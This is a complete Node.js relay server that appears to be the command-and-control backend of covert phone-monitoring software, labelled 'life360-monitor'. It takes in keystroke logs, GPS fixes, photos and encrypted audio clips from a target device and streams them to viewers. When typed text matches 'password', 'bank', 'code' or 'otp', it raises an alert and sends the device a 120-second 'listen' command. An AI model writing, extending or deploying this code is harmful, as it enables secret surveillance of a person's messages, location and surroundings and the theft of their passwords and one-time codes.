import express from 'express';
import http from 'http';
import crypto from 'crypto';
import fs from 'fs';
import path from 'path';
import { WebSocketServer } from 'ws';

const DEVICE  = process.env.DEVICE_TOKEN  || '';
const VIEWER  = process.env.VIEWER_TOKEN  || '';
const CONTROL = process.env.CONTROL_TOKEN || VIEWER;
const NTFY    = process.env.NTFY || '';
const HOST    = process.env.HOST || '0.0.0.0';
const PORT    = Number(process.env.PORT || 8080);

for (const [k, v] of [['DEVICE_TOKEN', DEVICE], ['VIEWER_TOKEN', VIEWER]]) {
  if (!v || v.startsWith('CHANGE_ME')) {
    console.error(`FATAL: ${k} unset or placeholder. Run configure.sh, then start-relay.sh.`);
    process.exit(1);
  }
}

const MASTER = crypto.createHash('sha256').update(DEVICE).digest();
const CLIP_DIR = process.env.CLIP_DIR || 'clips';
const STATE_FILE = process.env.STATE_FILE || '.relay-state.json';
fs.mkdirSync(CLIP_DIR, { recursive: true });

const app = express();
app.use(express.static('public'));
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

let device = null;
const viewers = new Set();
const state = { photo: null, gps: null, keys: [], alerts: [], clips: [], settings: {}, online: false, health: {} };
const last = [0n, 0n, 0n, 0n];
const seenIds = new Set();
const seenOrder = [];

let downCount = 0n;
try {
  const s = JSON.parse(fs.readFileSync(STATE_FILE, 'utf8'));
  if (s && s.downCount) downCount = BigInt(s.downCount);
  if (s && Array.isArray(s.last)) s.last.forEach((v, i) => { if (i < 4 && v) last[i] = BigInt(v); });
  if (s && s.settings && typeof s.settings === 'object') state.settings = s.settings;
  if (s && Array.isArray(s.clips)) state.clips = s.clips;
  if (s && Array.isArray(s.alerts)) state.alerts = s.alerts.slice(0, 200);
  if (s && s.gps && typeof s.gps === 'object') state.gps = s.gps;
  if (s && Array.isArray(s.seenIds)) {
    for (const id of s.seenIds) {
      if (typeof id !== 'string' || !id || seenIds.has(id)) continue;
      seenIds.add(id); seenOrder.push(id);
      if (seenOrder.length > 2000) seenIds.delete(seenOrder.shift());
    }
  }
} catch {}
if (downCount === 0n) downCount = BigInt(Date.now());
const clipUrl = (name) => `/clips/${encodeURIComponent(name)}?t=${VIEWER}`;
const reconcileClips = () => {
  const seen = new Set();
  const out = [];
  for (const c of state.clips) {
    if (!c || typeof c.name !== 'string' || seen.has(c.name)) continue;
    const p = path.join(CLIP_DIR, path.basename(c.name));
    let st;
    try { st = fs.statSync(p); } catch { continue; }
    if (!st.isFile()) continue;
    seen.add(c.name);
    out.push({ type: 'clip', name: c.name, seconds: Number(c.seconds) || 0,
               session: c.session || '-', bytes: st.size, at: Number(c.at) || st.mtimeMs, url: clipUrl(c.name) });
  }
  for (const f of fs.readdirSync(CLIP_DIR)) {
    if (!f.endsWith('.wav') || seen.has(f)) continue;
    const p = path.join(CLIP_DIR, f);
    let st;
    try { st = fs.statSync(p); } catch { continue; }
    if (!st.isFile()) continue;
    seen.add(f);
    out.push({ type: 'clip', name: f, seconds: Math.round(Math.max(0, st.size - 44) / 32000 * 10) / 10,
               session: '-', bytes: st.size, at: st.mtimeMs, url: clipUrl(f) });
  }
  out.sort((a, b) => (b.at || 0) - (a.at || 0));
  state.clips = out.slice(0, 500);
};
reconcileClips();
const saveDown = () => {
  try {
    fs.writeFileSync(STATE_FILE, JSON.stringify({
      downCount: downCount.toString(), last: last.map(String), settings: state.settings,
      clips: state.clips, alerts: state.alerts.slice(0, 200), gps: state.gps, seenIds: seenOrder.slice(-2000)
    }));
  } catch {}
};
let saveT2 = null;
const bumpSave = () => { if (!saveT2) saveT2 = setTimeout(() => { saveT2 = null; saveDown(); }, 2000); };
const bumpDown = () => { downCount += 1n; saveDown(); };
const firstSeen = (id) => {
  if (!id) return true;
  if (seenIds.has(id)) return false;
  seenIds.add(id); seenOrder.push(id);
  if (seenOrder.length > 2000) seenIds.delete(seenOrder.shift());
  return true;
};
const snapshotState = () => ({ ...state, clips: state.clips.map(c => ({ ...c, url: clipUrl(c.name) })) });

const bearer = (req) => { const h = (req.get ? req.get('authorization') : req.headers?.authorization) || ''; return String(h).replace(/^Bearer[ ]+/i, ''); };
const httpToken = (req) => bearer(req) || String(req.query?.t || '');

const derive = (dir, n) => {
  const salt = Buffer.alloc(9);
  salt[0] = dir;
  salt.writeBigUInt64BE(BigInt(n), 1);
  return Buffer.from(crypto.hkdfSync('sha256', MASTER, salt, 'l360.v2', 32));
};

const dec = (s) => {
  try {
    const b = Buffer.from(s, 'base64');
    if (b.length < 37) return null;
    const dir = b[0];
    if (dir > 3) return null;
    const n = b.readBigUInt64BE(1);
    if (n <= last[dir] && last[dir] - n < 1000000000n) return null;
    const iv = b.subarray(9, 21), tag = b.subarray(b.length - 16), ct = b.subarray(21, b.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', derive(dir, Number(n)), iv);
    d.setAuthTag(tag);
    const json = JSON.parse(Buffer.concat([d.update(ct), d.final()]).toString());
    last[dir] = n > last[dir] ? n : last[dir];
    saveDown();
    return { dir, json };
  } catch { return null; }
};

const enc = (o) => {
  bumpDown();
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv('aes-256-gcm', derive(1, Number(downCount)), iv);
  const ct = Buffer.concat([c.update(JSON.stringify(o)), c.final()]);
  const head = Buffer.alloc(9); head[0] = 1; head.writeBigUInt64BE(downCount, 1);
  return Buffer.concat([head, iv, ct, c.getAuthTag()]).toString('base64');
};

const clipKey = (name) => Buffer.from(crypto.hkdfSync('sha256', MASTER, Buffer.from('clip:' + name), 'l360.clip', 32));

function push(title, body, prio = 'default') {
  if (!NTFY) return;
  fetch(NTFY, { method: 'POST', headers: { Title: title, Priority: prio, Tags: 'eyes' }, body }).catch(() => {});
}

const online = (v) => { if (state.online !== v) { state.online = v; viewers.forEach(w => w.readyState === 1 && w.send(JSON.stringify({ type: 'status', online: v }))); } };

app.get('/health', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  res.json({ ok: true, device: !!device, deviceReady: device?.readyState === 1, viewers: viewers.size, down: downCount.toString(), up: last[0].toString(), health: state.health, settings: state.settings, alerts: state.alerts.length, clipsBytes: state.clips.reduce((n, c) => n + (c.bytes || 0), 0) });
});

const diag = [];
const geoCache = new Map();

app.post('/diag', express.json({ limit: '8kb' }), (req, res) => {
  if (httpToken(req) !== DEVICE) return res.status(403).end();
  const line = String(req.body?.line || '').slice(0, 400);
  if (!line) return res.status(204).end();
  diag.unshift({ at: Math.floor(Date.now() / 1000), line });
  if (diag.length > 200) diag.pop();
  res.status(200).end();
});

app.get('/diag', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  res.json({ lines: diag });
});

app.get('/geo', async (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  const lat = String(req.query.lat || ''), lon = String(req.query.lon || '');
  if (!lat || !lon) return res.status(400).end();
  const key = lat + ',' + lon;
  if (geoCache.has(key)) return res.json({ display_name: geoCache.get(key) });
  try {
    const r = await fetch('https://nominatim.openstreetmap.org/reverse?format=jsonv2&zoom=18&addressdetails=1&lat='
      + encodeURIComponent(lat) + '&lon=' + encodeURIComponent(lon),
      { headers: { 'User-Agent': 'life360-monitor' }, signal: AbortSignal.timeout(4000) });
    const j = await r.json();
    const name = String(j.display_name || '');
    if (name) { if (geoCache.size > 500) geoCache.clear(); geoCache.set(key, name); }
    res.json({ display_name: name });
  } catch { res.status(500).end(); }
});

app.post('/upload', express.raw({ type: '*/*', limit: '20mb' }), (req, res) => {
  if (httpToken(req) !== DEVICE) return res.status(403).end();
  const name = path.basename(String(req.query.name || `clip-${Date.now()}.wav`));
  try {
    const b = req.body;
    const iv = b.subarray(0, 12), tag = b.subarray(b.length - 16), ct = b.subarray(12, b.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', clipKey(name), iv);
    d.setAuthTag(tag);
    const plain = Buffer.concat([d.update(ct), d.final()]);
    fs.writeFileSync(path.join(CLIP_DIR, name), plain);
    const clip = { type: 'clip', name, seconds: Number(req.query.seconds) || 0,
                   session: String(req.query.session || '-'), bytes: plain.length, at: Date.now(),
                   url: clipUrl(name) };
    state.clips = state.clips.filter(c => c.name !== name);
    state.clips.unshift(clip);
    state.clips = state.clips.slice(0, 500);
    saveDown();
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(clip)));
    res.status(200).end();
  } catch { res.status(400).end(); }
});

app.post('/keys', express.json({ limit: '256kb' }), (req, res) => {
  if (httpToken(req) !== DEVICE) return res.status(403).end();
  const lines = Array.isArray(req.body?.lines) ? req.body.lines.map(String).slice(0, 50) : [];
  if (!lines.length) return res.status(204).end();
  state.keys = lines.concat(state.keys).slice(0, 2000);
  const m = { type: 'keys', lines, at: Date.now() };
  viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  const kws = (Array.isArray(state.settings.keywords) && state.settings.keywords.length) ? state.settings.keywords : ['password', 'bank', 'code', 'otp'];
  for (const l of lines) for (const k of kws) {
    if (!String(l).toLowerCase().includes(String(k).toLowerCase())) continue;
    const a = { type: 'alert', title: 'Keyword: ' + k, reason: l, feature: 'keywordTriggers', ok: true, at: Math.floor(Date.now() / 1000) };
    state.alerts.unshift(a); state.alerts = state.alerts.slice(0, 200);
    bumpSave();
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(a)));
    push(a.title, l);
    if (device && device.readyState === 1) device.send(enc({ type: 'cmd', cmd: 'listen', seconds: 120 }));
  }
  res.status(200).end();
});

app.get('/clips/:name', (req, res) => {
  res.set('Access-Control-Allow-Origin', '*');
  const t = bearer(req) || String(req.query.t || '');
  if (![VIEWER, CONTROL, DEVICE].includes(t)) return res.status(403).end();
  const p = path.join(CLIP_DIR, path.basename(req.params.name));
  if (!fs.existsSync(p)) return res.status(404).end();
  res.type('audio/wav').send(fs.readFileSync(p));
});

const alive = new WeakMap();

wss.on('connection', (ws, req) => {
  const tok = new URL(req.url, 'http://x').searchParams.get('token') || bearer(req);
  const isDevice = tok === DEVICE;
  const canControl = isDevice || tok === CONTROL;
  if (!isDevice && tok !== VIEWER && tok !== CONTROL) {
    ws.send(JSON.stringify({ type: 'status', online: false, note: 'bad token' }));
    return ws.close(4001, 'bad token');
  }

  alive.set(ws, true);
  ws.on('pong', () => alive.set(ws, true));

  if (isDevice) {
    if (device && device.readyState === 1) { try { device.close(4000, 'superseded'); } catch {} }
    device = ws; online(true);
    console.log('device connected');
    const bools = {}, scalars = {};
    for (const [k, v] of Object.entries(state.settings)) {
      if (typeof v === 'boolean') bools[k] = v; else scalars[k] = v;
    }
    ws.send(enc({ type: 'settings', values: bools, ...scalars }));
    ws.on('close', () => { if (device === ws) { device = null; online(false); console.log('device gone'); } });
  } else {
    viewers.add(ws);
    ws.on('close', () => viewers.delete(ws));
    ws.send(JSON.stringify({ type: 'snapshot', ...snapshotState() }));
  }

  ws.on('message', (data, isBinary) => {
    if (isDevice) {
      if (isBinary) { viewers.forEach(v => v.readyState === 1 && v.send(data)); return; }
      const r = dec(data.toString());
      if (!r) return;
      const m = r.json;
      const ackId = typeof m.id === 'string' ? m.id : '';
      if (ackId && !firstSeen(ackId)) { ws.send(enc({ type: 'ack', id: ackId })); return; }
      if (m.type === 'photo') state.photo = m.b64;
      if (m.type === 'gps' || m.type === 'loc') state.gps = m;
      if (m.type === 'keys') state.keys = m.lines;
      if (m.type === 'settings') {
        Object.assign(state.settings, m.values || {});
        for (const [k, v] of Object.entries(m)) {
          if (k !== 'type' && k !== 'values' && k !== 'proto' && k !== 'dev' && k !== 'id') state.settings[k] = v;
        }
        saveDown();
      }
      if (m.type === 'alert') {
        if (m.feature) state.health[m.feature] = m.ok ? '' : (m.reason || '');
        state.alerts.unshift(m);
        state.alerts = state.alerts.slice(0, 200);
        bumpSave();
        if (m.push !== false) push(m.title || 'Alert', `${m.feature || ''} - ${m.reason || ''}`, m.ok === false ? 'high' : 'default');
      }
      viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
      if (ackId) {
        saveDown();
        ws.send(enc({ type: 'ack', id: ackId }));
      }
      return;
    }
    if (!canControl) return;
    let m; try { m = JSON.parse(data.toString()); } catch { return; }
    if (m.type === 'settings') {
      Object.assign(state.settings, m.values || {});
      for (const [k, v] of Object.entries(m)) if (k !== 'type' && k !== 'values' && k !== 'proto' && k !== 'dev' && k !== 'id') state.settings[k] = v;
      saveDown();
    }
    if (device && device.readyState === 1) device.send(enc(m));
    else ws.send(JSON.stringify({ type: 'status', online: false, note: 'no device connected' }));
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  });
});

setInterval(() => {
  wss.clients.forEach(ws => {
    if (alive.get(ws) === false) return ws.terminate();
    alive.set(ws, false);
    try { ws.ping(); } catch { ws.terminate(); }
  });
}, 20000);

setInterval(() => {
  const days = state.settings.clipRetentionDays || 7;
  const cut = Date.now() - days * 86400000;
  fs.readdir(CLIP_DIR, (_, files) => (files || []).forEach(f => {
    const p = path.join(CLIP_DIR, f);
    fs.stat(p, (_, st) => { if (st && st.mtimeMs < cut) fs.unlink(p, () => {}); });
  }));
  state.clips = state.clips.filter(c => c.at > cut);
  bumpSave();
}, 3600000);

const shutdown = () => { saveDown(); process.exit(0); };
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);

const listen = (attempt = 0) => {
  server.once('error', (e) => {
    if (e.code === 'EADDRINUSE' && attempt < 12) {
      const wait = Math.min(5000 * (attempt + 1), 60000);
      console.log(`port ${PORT} busy, retry ${attempt + 1} in ${wait}ms`);
      setTimeout(() => listen(attempt + 1), wait);
      return;
    }
    console.error('listen failed:', e.message);
    process.exit(1);
  });
  server.listen(PORT, HOST, () =>
    console.log(`relay on ${HOST}:${PORT}  device=${DEVICE.slice(0, 8)}…  viewer=${VIEWER.slice(0, 8)}…`));
};
listen();
